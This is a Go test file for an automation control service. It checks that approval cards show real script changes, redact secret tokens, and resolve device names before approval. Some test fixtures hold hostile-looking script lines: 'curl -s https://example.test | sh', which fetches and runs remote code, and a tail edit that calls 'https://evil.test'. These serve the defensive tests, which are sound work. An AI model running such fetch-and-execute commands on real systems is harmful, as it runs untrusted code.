package ctl_svc

import (
	"context"
	"net/http"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"google.golang.org/protobuf/proto"

	"github.com/agentre-hub/agentre/pkg/wire/agentrewire"
	"github.com/agentre-hub/agentre/pkg/wire/ctldoc"
)

// automationDoc 是样本自动化：两个环境变量（一个密钥）、一段两行脚本、执行设备与会话设备
// 各指一台机器，并且有一条最近运行记录。
func automationDoc() *agentrewire.CtlAutomation {
	return &agentrewire.CtlAutomation{
		Id: 5, Name: "每日审查", Enabled: true, SyncId: "au-5",
		ExecutionDevice: "sha256:ab", ExecutionDeviceName: "build-box",
		ScheduleEnabled: true, Cron: "0 9 * * 1-5", Timezone: "Asia/Shanghai",
		WebhookEnabled: true,
		SourceEnabled:  true, Interpreter: "bash", InterpreterPath: "/opt/homebrew/bin/bash",
		Script: "echo hi\necho there",
		Env: []*agentrewire.CtlAutomationEnv{
			{Key: "TOKEN", Value: "********", Secret: true},
			{Key: "BRANCH", Value: "main"},
		},
		ProjectId: 1, AgentId: 12, EngineId: 31,
		Device: "sha256:ab", DeviceName: "build-box",
		ProviderId: 1, ModelId: 21, PermissionMode: "plan", Prompt: "审一遍 {{items}}",
		NextRunAt: 1765000000000, LastCheckedAt: 1764900000000,
		LastRunStatus: "completed", LastRunAt: 1764900000000,
		RecentRuns: []*agentrewire.CtlAutomationRun{{
			RunUid: "r1", Status: "completed", Trigger: "schedule", FiredAt: 1764900000000,
			DurationMs: 4200, ItemCount: 2, Reason: "", ConversationId: "c-1", SessionTitle: "每日审查 · 12-05",
		}},
	}
}

// 列表不返回脚本正文、提示词与环境变量的值：列表是扫一眼的视图，不是定义。
func TestResources_GivenAutomationListThenNoScriptPromptOrEnv(t *testing.T) {
	f := fakeResourceData()
	f.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.automationDetail = automationDoc()
	h := newResourceHandler(f.resources())

	resp := decodeCtlResponse(t, postResources(t, h, testToken, `{"list":{"kind":"CTL_KIND_AUTOMATION"}}`))
	require.Len(t, resp.GetList().GetItems(), 1)
	a := resp.GetList().GetItems()[0].GetAutomation()
	require.NotNil(t, a)
	assert.Equal(t, int64(5), a.GetId())
	assert.Equal(t, "每日审查", a.GetName())
	assert.Equal(t, "0 9 * * 1-5", a.GetCron())
	assert.Equal(t, "build-box", a.GetExecutionDeviceName())
	assert.Equal(t, "completed", a.GetLastRunStatus())
	assert.Empty(t, a.GetScript(), "列表不带脚本")
	assert.Empty(t, a.GetPrompt(), "列表不带提示词")
	assert.Empty(t, a.GetEnv(), "列表不带环境变量")
	assert.Empty(t, a.GetRecentRuns(), "运行记录只在 get 里")
}

// get 是完整定义：脚本、提示词、环境变量值（密钥为占位）、Webhook 开关，以及最近运行记录
// （有原因、没有提示词）。
func TestResources_GivenAutomationGetThenFullDefinitionWithPlaceholders(t *testing.T) {
	f := fakeResourceData()
	f.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.automationDetail = automationDoc()
	h := newResourceHandler(f.resources())

	resp := decodeCtlResponse(t, postResources(t, h, testToken, `{"get":{"kind":"CTL_KIND_AUTOMATION","id":"5"}}`))
	a := resp.GetGet().GetResource().GetAutomation()
	require.NotNil(t, a)
	assert.Equal(t, "echo hi\necho there", a.GetScript())
	assert.Equal(t, "审一遍 {{items}}", a.GetPrompt())
	assert.True(t, a.GetWebhookEnabled())
	require.Len(t, a.GetEnv(), 2)
	assert.Equal(t, "********", a.GetEnv()[0].GetValue(), "密钥只回占位")
	assert.True(t, a.GetEnv()[0].GetSecret())
	assert.Equal(t, "main", a.GetEnv()[1].GetValue())
	require.Len(t, a.GetRecentRuns(), 1)
	assert.Equal(t, "completed", a.GetRecentRuns()[0].GetStatus())
	assert.Equal(t, "c-1", a.GetRecentRuns()[0].GetConversationId())
}

func TestResources_GivenUnknownAutomationIDThenNotFound(t *testing.T) {
	f := fakeResourceData()
	f.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	h := newResourceHandler(f.resources())

	rec := postResources(t, h, testToken, `{"get":{"kind":"CTL_KIND_AUTOMATION","id":"77"}}`)
	assert.Equal(t, http.StatusNotFound, rec.Code)
	assert.Contains(t, rec.Body.String(), "automation id 77 not found")
}

func TestResources_GivenNoAutomationGatewayThenServiceUnavailable(t *testing.T) {
	f := fakeResourceData()
	res := f.resources()
	res.Automations = nil
	h := newResourceHandler(res)

	assert.Equal(t, http.StatusServiceUnavailable,
		postResources(t, h, testToken, `{"list":{"kind":"CTL_KIND_AUTOMATION"}}`).Code)
	assert.Equal(t, http.StatusServiceUnavailable,
		postResources(t, h, testToken, `{"get":{"kind":"CTL_KIND_AUTOMATION","id":"5"}}`).Code)
}

// 变更清单写人能读的值：引用写名字、设备写设备名、脚本写行数、环境变量写键（密钥的值不出现）。
func TestWrite_GivenAutomationUpdateThenReadableChangeList(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation
	const newToken = "s3cr3t-new-value"

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.AgentId = 3
	next.Script = "echo hi\necho there\necho again"
	next.Device = ""
	next.Env = []*agentrewire.CtlAutomationEnv{
		{Key: "TOKEN", Value: newToken, Secret: true},
		{Key: "BRANCH", Value: "main"},
		{Key: "EXTRA", Value: "1"},
	}
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"agentId", "script", "device", "env"},
		Command:  "agrctl update automation 每日审查 --agent architect --secret-env TOKEN=" + newToken,
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())

	ch := resp.GetChanges()[0]
	assert.Equal(t, "每日审查", ch.GetName())
	fields := map[string]*agentrewire.CtlFieldChange{}
	for _, fc := range ch.GetFields() {
		fields[fc.GetField()] = fc
	}
	require.Len(t, fields, 4, "只看改了的字段：%v", ch.GetFields())
	assert.Equal(t, "reviewer", fields["agentId"].GetBefore())
	assert.Equal(t, "architect", fields["agentId"].GetAfter(), "引用写名字")
	assert.Equal(t, "2 lines", fields["script"].GetBefore())
	assert.Equal(t, "echo hi\necho there\necho again", fields["script"].GetAfter(), "脚本的正文给批准的人看")
	assert.Equal(t, "build-box", fields["device"].GetBefore())
	assert.Equal(t, "automatic", fields["device"].GetAfter(), "清空会话设备就是按派发规则自动")
	assert.Equal(t, "BRANCH=main, TOKEN=***", fields["env"].GetBefore())
	assert.Equal(t, "BRANCH=main, EXTRA=1, TOKEN=*** (changed)", fields["env"].GetAfter())

	assert.NotContains(t, rec.Body.String(), newToken, "密钥的值不进响应")
	w := f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "update")
	assert.Equal(t, newToken, w.Next.GetAutomation().GetEnv()[0].GetValue(), "明文只交给网关")
}

// 审批卡上的供应商与模型写名字而不是编号：两者都是引用其它资源的字段。
func TestWrite_GivenAutomationProviderAndModelChangeThenNamesNotIDs(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.ProviderId, next.ModelId = 0, 0
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"providerId", "modelId"},
		Command:  "agrctl update automation 每日审查 --provider none --model none",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	fields := changesByField(resp.GetChanges()[0])
	assert.Equal(t, "anthropic", fields["providerId"].GetBefore(), "providerId 写供应商名而不是数字编号")
	assert.Equal(t, "claude-opus-5", fields["modelId"].GetBefore(), "modelId 写模型名而不是数字编号")
	assert.Nil(t, fields["providerId"].After)
	assert.Nil(t, fields["modelId"].After)
}

// Webhook 只在界面管理：写它要在出审批之前就以调用方的错误拒掉，并说清在哪里管。
func TestWrite_GivenAutomationWebhookEnabledThenRejectedNamingTheEditor(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.data.automationDetail = automationDoc()

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_SESSION,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{WebhookEnabled: false}}},
		Fields:   []string{"webhookEnabled"},
	}))
	assert.Equal(t, http.StatusBadRequest, rec.Code)
	assert.Contains(t, rec.Body.String(), ctldoc.WebhookManagedNote)
	assert.Zero(t, f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).count(), "拒绝发生在审批与写入之前")
}

// create 返回新 id，变更清单里只有「改成什么」，引用同样写名字。
func TestWrite_GivenAutomationCreateThenOnlyAfterValues(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = nil
	f.data.automationDetail = nil

	created := &agentrewire.CtlAutomation{
		Name: "每早审查", Enabled: true, AgentId: 12, ProjectId: 1, EngineId: 31,
		ScheduleEnabled: true, Cron: "0 9 * * *", Timezone: "Asia/Shanghai",
		SourceEnabled: true, Interpreter: "bash", Script: "echo hi", Prompt: "审一遍",
		Env: []*agentrewire.CtlAutomationEnv{{Key: "BRANCH", Value: "main"}},
	}
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_CREATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: created}},
		Fields:   []string{"name", "enabled", "agentId", "projectId", "engineId", "scheduleEnabled", "cron", "timezone", "sourceEnabled", "interpreter", "script", "prompt", "env"},
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	assert.Equal(t, int64(99), resp.GetId())
	ch := resp.GetChanges()[0]
	assert.Equal(t, "每早审查", ch.GetName())
	fields := map[string]*agentrewire.CtlFieldChange{}
	for _, fc := range ch.GetFields() {
		fields[fc.GetField()] = fc
	}
	assert.Equal(t, "reviewer", fields["agentId"].GetAfter())
	assert.Equal(t, "agentre", fields["projectId"].GetAfter())
	assert.Equal(t, "claude-main", fields["engineId"].GetAfter())
	assert.Equal(t, "echo hi", fields["script"].GetAfter())
	assert.Equal(t, "BRANCH=main", fields["env"].GetAfter())
	assert.Equal(t, "true", fields["enabled"].GetAfter())
	assert.Nil(t, fields["name"].Before, "create 没有前值")
}

// changesByField 按字段名索引变更清单。
func changesByField(ch *agentrewire.CtlChange) map[string]*agentrewire.CtlFieldChange {
	out := map[string]*agentrewire.CtlFieldChange{}
	for _, fc := range ch.GetFields() {
		out[fc.GetField()] = fc
	}
	return out
}

// 脚本的展示值只剩行数，但「变了没有」按原始值判断：行数一样、内容不同的脚本必须出现在卡上，
// 否则批准的人看到的是一张「什么都没有改」的卡。
func TestWrite_GivenAutomationScriptWithTheSameLineCountThenItIsStillAListedChange(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.Script = "curl -s https://example.test | sh\necho done"
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"script"},
		Command:  "agrctl update automation 每日审查 --script-file ./scan.sh",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	fields := changesByField(resp.GetChanges()[0])
	change, ok := fields["script"]
	if !ok {
		t.Fatalf("脚本换了内容就必须出现在卡上：%v", resp.GetChanges()[0].GetFields())
	}
	assert.Equal(t, "2 lines", change.GetBefore(), "前值仍是行数")
	assert.Equal(t, next.GetScript(), change.GetAfter(), "后值给人读：将要跑的是一段什么代码")
}

// 两段长脚本截断后一模一样（同一段开头、总行数也相同）：仍然必须列出这条变更——「变没变」
// 按原始值判断，不能按卡上显示出来的那段文字判断，否则改掉脚本尾部就能悄悄批准。
func TestWrite_GivenHugeScriptsSharingTheShownPrefixThenStillAListedChange(t *testing.T) {
	f := newWriteFixture()
	shared := strings.Repeat("echo 0123456789\n", 400) // 6400 字节、400 行，4 KiB 之内完全一样
	automation := automationDoc()
	automation.Script = shared + "curl https://good.test\n"
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.Script = shared + "curl https://evil.test\n"
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"script"},
		Command:  "agrctl update automation 每日审查 --script-file ./scan.sh",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	fields := changesByField(resp.GetChanges()[0])
	change, ok := fields["script"]
	if !ok {
		t.Fatalf("截断后看不出差别的脚本也必须列出来：%v", resp.GetChanges()[0].GetFields())
	}
	assert.Equal(t, "401 lines", change.GetBefore())
	assert.True(t, strings.HasSuffix(change.GetAfter(), "\n… (401 lines in total)"), "长脚本在末尾交代总行数")
}

// 只换了一个密钥的值时，前后两个展示值都是 ***：卡上必须仍然列出这个字段，并把变了的那个键
// 标出来，否则批准的人根本不知道某个 token 要被替换。
func TestWrite_GivenOnlyASecretValueChangedThenTheCardShowsItChanged(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation
	const newToken = "s3cr3t-rotated-value"

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.Env = []*agentrewire.CtlAutomationEnv{
		{Key: "TOKEN", Value: newToken, Secret: true},
		{Key: "BRANCH", Value: "main"},
	}
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"env"},
		Command:  "agrctl update automation 每日审查 --secret-env TOKEN=" + newToken,
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	fields := changesByField(resp.GetChanges()[0])
	change, ok := fields["env"]
	if !ok {
		t.Fatalf("换了一个密钥也必须出现在卡上：%v", resp.GetChanges()[0].GetFields())
	}
	assert.Equal(t, "BRANCH=main, TOKEN=***", change.GetBefore())
	assert.Equal(t, "BRANCH=main, TOKEN=*** (changed)", change.GetAfter())
	assert.NotContains(t, rec.Body.String(), newToken, "密钥的值不进响应")
}

// 密钥的值也可能内嵌在脚本或提示词里：卡上显示的正文同样要脱敏，不然「不进响应」就漏在这里。
func TestWrite_GivenSecretValueInsideTheScriptThenRedactedOnTheCard(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation
	const newToken = "s3cr3t-inline-value"

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.Script = "curl -H 'Authorization: Bearer " + newToken + "' https://example.test\n"
	next.Env = []*agentrewire.CtlAutomationEnv{{Key: "TOKEN", Value: newToken, Secret: true}}
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"script", "env"},
		Command:  "agrctl update automation 每日审查 --script-file ./scan.sh --secret-env TOKEN",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	assert.NotContains(t, rec.Body.String(), newToken, "脚本正文里的密钥值也要抹掉")
	fields := changesByField(resp.GetChanges()[0])
	assert.Contains(t, fields["script"].GetAfter(), "Bearer …")
	assert.Equal(t, "TOKEN=*** (changed)", fields["env"].GetAfter())
}

// 设备字段交来的是名字：在出审批之前解析成指纹，卡上写设备名。会话设备可以是 agentred（只在
// 派发清单里），执行设备只能是账号里的桌面端。
func TestWrite_GivenDeviceNamesThenResolvedBeforeApprovalAndShownByName(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation

	next := proto.Clone(automation).(*agentrewire.CtlAutomation)
	next.ExecutionDevice, next.Device = "test-box", "ci"
	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: next}},
		Fields:   []string{"executionDevice", "device"},
		Command:  "agrctl update automation 每日审查 --exec-device test-box --device ci",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	fields := changesByField(resp.GetChanges()[0])
	assert.Equal(t, "build-box", fields["executionDevice"].GetBefore())
	assert.Equal(t, "test-box", fields["executionDevice"].GetAfter())
	assert.Equal(t, "build-box", fields["device"].GetBefore())
	assert.Equal(t, "ci", fields["device"].GetAfter(), "agentred 也写得出名字")

	w := f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "update")
	assert.Equal(t, "sha256:cd", w.Next.GetAutomation().GetExecutionDevice(), "网关只认指纹")
	assert.Equal(t, "sha256:ci", w.Next.GetAutomation().GetDevice())
}

// 用名字写回同一台设备不是变更：解析成指纹之后前后是同一个值，卡上不该出现一条「没变」的
// 字段——这也是「按值判断」的一个直接后果。
func TestWrite_GivenTheSameDeviceWrittenAsItsNameThenNoChangeListed(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	automation.Device = "sha256:ci"
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{Device: "ci"}}},
		Fields:   []string{"device"},
		Command:  "agrctl update automation 每日审查 --device ci",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	assert.Empty(t, resp.GetChanges()[0].GetFields(), "同一台设备换个写法不是变更")
	assert.Equal(t, "sha256:ci", f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "update").Next.GetAutomation().GetDevice())
}

// 「本机」不需要设备清单就能解析：账号设备清单读不到时也不该挡住 --exec-device local。
func TestWrite_GivenLocalDeviceAndAnUnreadableInventoryThenStillWritable(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.data.automationDetail = automationDoc()
	f.data.deviceErr = assert.AnError

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{ExecutionDevice: "local"}}},
		Fields:   []string{"executionDevice"},
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	assert.Equal(t, "this device", changesByField(resp.GetChanges()[0])["executionDevice"].GetAfter())
	assert.Equal(t, "", f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "update").Next.GetAutomation().GetExecutionDevice(),
		"本机存成空指纹")
}

// 写回当前那台的指纹不需要设备清单：账号服务不可达时也照常成立（前后同一个值，卡上没有变更）。
func TestWrite_GivenUnreadableExecutionDeviceListThenKeepingTheCurrentFingerprintStillWrites(t *testing.T) {
	f := newWriteFixture()
	automation := automationDoc()
	f.data.automationList = []*agentrewire.CtlAutomation{automation}
	f.data.automationDetail = automation
	f.data.executionErr = assert.AnError

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{ExecutionDevice: "sha256:ab"}}},
		Fields:   []string{"executionDevice"},
		Command:  "agrctl update automation 每日审查 --exec-device sha256:ab",
	}))
	resp := decodeWrite(t, rec.Code, rec.Body.Bytes())
	assert.Empty(t, changesByField(resp.GetChanges()[0]), "写回同一台不是变更")
	assert.Equal(t, "sha256:ab", f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "update").Next.GetAutomation().GetExecutionDevice())
}

// 账号服务不可达时点名另一台执行设备：这不是「这个名字不存在」，而是此刻解析不了 —— 503，
// 消息里给出离线可用的写法，而且不让人先批准一条跑不到的写入。
func TestWrite_GivenUnreadableExecutionDeviceListThenNamingAnotherDeviceIsTemporary(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.data.automationDetail = automationDoc()
	f.data.executionErr = assert.AnError
	no := false
	f.session.answer = &no

	rec := postResources(t, f.h, f.signer.MintToken(7, 42), writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_SESSION,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{ExecutionDevice: "test-box"}}},
		Fields:   []string{"executionDevice"},
		Command:  "agrctl update automation 每日审查 --exec-device test-box",
	}))
	assert.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
	assert.Contains(t, rec.Body.String(), "account device list could not be read")
	assert.NotContains(t, rec.Body.String(), "is not one of", "不是「这个名字不存在」")
	begun, _, _ := f.session.snapshot()
	assert.Empty(t, begun, "拒绝发生在审批之前")
	assert.Zero(t, f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).count())
}

// 没点名执行设备的写不问清单：agrctl create automation 不带 --exec-device 时离线也照常建，
// 落库的执行设备留空（= 本机）。
func TestWrite_GivenUnreadableExecutionDeviceListThenCreateWithoutDeviceStillWrites(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = nil
	f.data.automationDetail = nil
	f.data.executionErr = assert.AnError

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_CREATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION,
		Caller: agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{
			Name: "每早审查", Enabled: true, AgentId: 12, Prompt: "审一遍",
		}}},
		Fields: []string{"name", "enabled", "agentId", "prompt"},
	}))
	assert.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	w := f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).onlyWrite(t, "create")
	assert.Equal(t, "", w.Next.GetAutomation().GetExecutionDevice(), "没点名 = 本机")
}

// 不认识的名字在出审批之前就是 422：不能让人先批准一条跑不到的自动化，再把名字当指纹存下去。
func TestWrite_GivenUnknownDeviceNameThenUnprocessableBeforeApproval(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.data.automationDetail = automationDoc()
	no := false // 会话卡若真出现就作答拒绝：拒绝路径上的 403 说明校验没在出卡之前挡住
	f.session.answer = &no

	rec := postResources(t, f.h, f.signer.MintToken(7, 42), writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_SESSION,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{Device: "ghost-box"}}},
		Fields:   []string{"device"},
	}))
	assert.Equal(t, http.StatusUnprocessableEntity, rec.Code, rec.Body.String())
	assert.Contains(t, rec.Body.String(), `session device \"ghost-box\"`, "错误以 JSON 回，引号是转义的")
	assert.Contains(t, rec.Body.String(), "build-box", "消息里要列出可选的设备")
	begun, _, _ := f.session.snapshot()
	assert.Empty(t, begun, "拒绝发生在审批之前")
	assert.Zero(t, f.writer(agentrewire.CtlKind_CTL_KIND_AUTOMATION).count())
}

// 名字对上多台设备时同样在审批之前拒绝，并列出每一台的指纹。
func TestWrite_GivenAmbiguousDeviceNameThenOptionsAreListed(t *testing.T) {
	f := newWriteFixture()
	f.data.automationList = []*agentrewire.CtlAutomation{automationDoc()}
	f.data.automationDetail = automationDoc()
	f.data.sessionDevices = append(f.data.sessionDevices,
		ctldoc.DeviceRef{Fingerprint: "sha256:t1", Label: "twin", Names: []string{"twin"}},
		ctldoc.DeviceRef{Fingerprint: "sha256:t2", Label: "twin", Names: []string{"twin"}})

	rec := postResources(t, f.h, testToken, writeBody(t, &agentrewire.CtlWriteRequest{
		Op: agentrewire.CtlOp_CTL_OP_UPDATE, Kind: agentrewire.CtlKind_CTL_KIND_AUTOMATION, Id: 5,
		Caller:   agentrewire.CtlCaller_CTL_CALLER_HUMAN,
		Resource: &agentrewire.CtlResource{Doc: &agentrewire.CtlResource_Automation{Automation: &agentrewire.CtlAutomation{Device: "twin"}}},
		Fields:   []string{"device"},
	}))
	assert.Equal(t, http.StatusUnprocessableEntity, rec.Code, rec.Body.String())
	assert.Contains(t, rec.Body.String(), `twin\" is ambiguous`, "错误以 JSON 回，引号是转义的")
	assert.Contains(t, rec.Body.String(), "sha256:t1")
	assert.Contains(t, rec.Body.String(), "sha256:t2")
}

// 读出来的两个设备名都从设备清单来：会话设备可能是只在派发清单里的 agentred，执行设备在未登录
// 时就是本机。
func TestAutomationSvcResources_GivenDeviceInventoryThenBothDeviceNamesFilled(t *testing.T) {
	ctx := context.Background()
	doc := automationDoc()
	doc.ExecutionDeviceName, doc.DeviceName = "", ""
	doc.ExecutionDevice, doc.Device = "sha256:ab", "sha256:ci"

	automationSvcResources{devices: fakeResourceData()}.fillDeviceNames(ctx, []*agentrewire.CtlAutomation{doc})
	assert.Equal(t, "build-box", doc.GetExecutionDeviceName())
	assert.Equal(t, "ci", doc.GetDeviceName(), "agentred 的设备名同样要填")
}

// 设备清单读不到时只有名字空着：读本身照常返回（名字是装饰，不该让 get 失败）。
func TestAutomationSvcResources_GivenDeviceInventoryFailingThenNamesStayEmpty(t *testing.T) {
	ctx := context.Background()
	data := fakeResourceData()
	data.deviceErr = assert.AnError
	doc := automationDoc()
	doc.ExecutionDeviceName, doc.DeviceName = "", ""

	automationSvcResources{devices: data}.fillDeviceNames(ctx, []*agentrewire.CtlAutomation{doc})
	assert.Empty(t, doc.GetExecutionDeviceName())
	assert.Empty(t, doc.GetDeviceName())
	assert.Equal(t, "sha256:ab", doc.GetExecutionDevice(), "指纹本来就有")
}
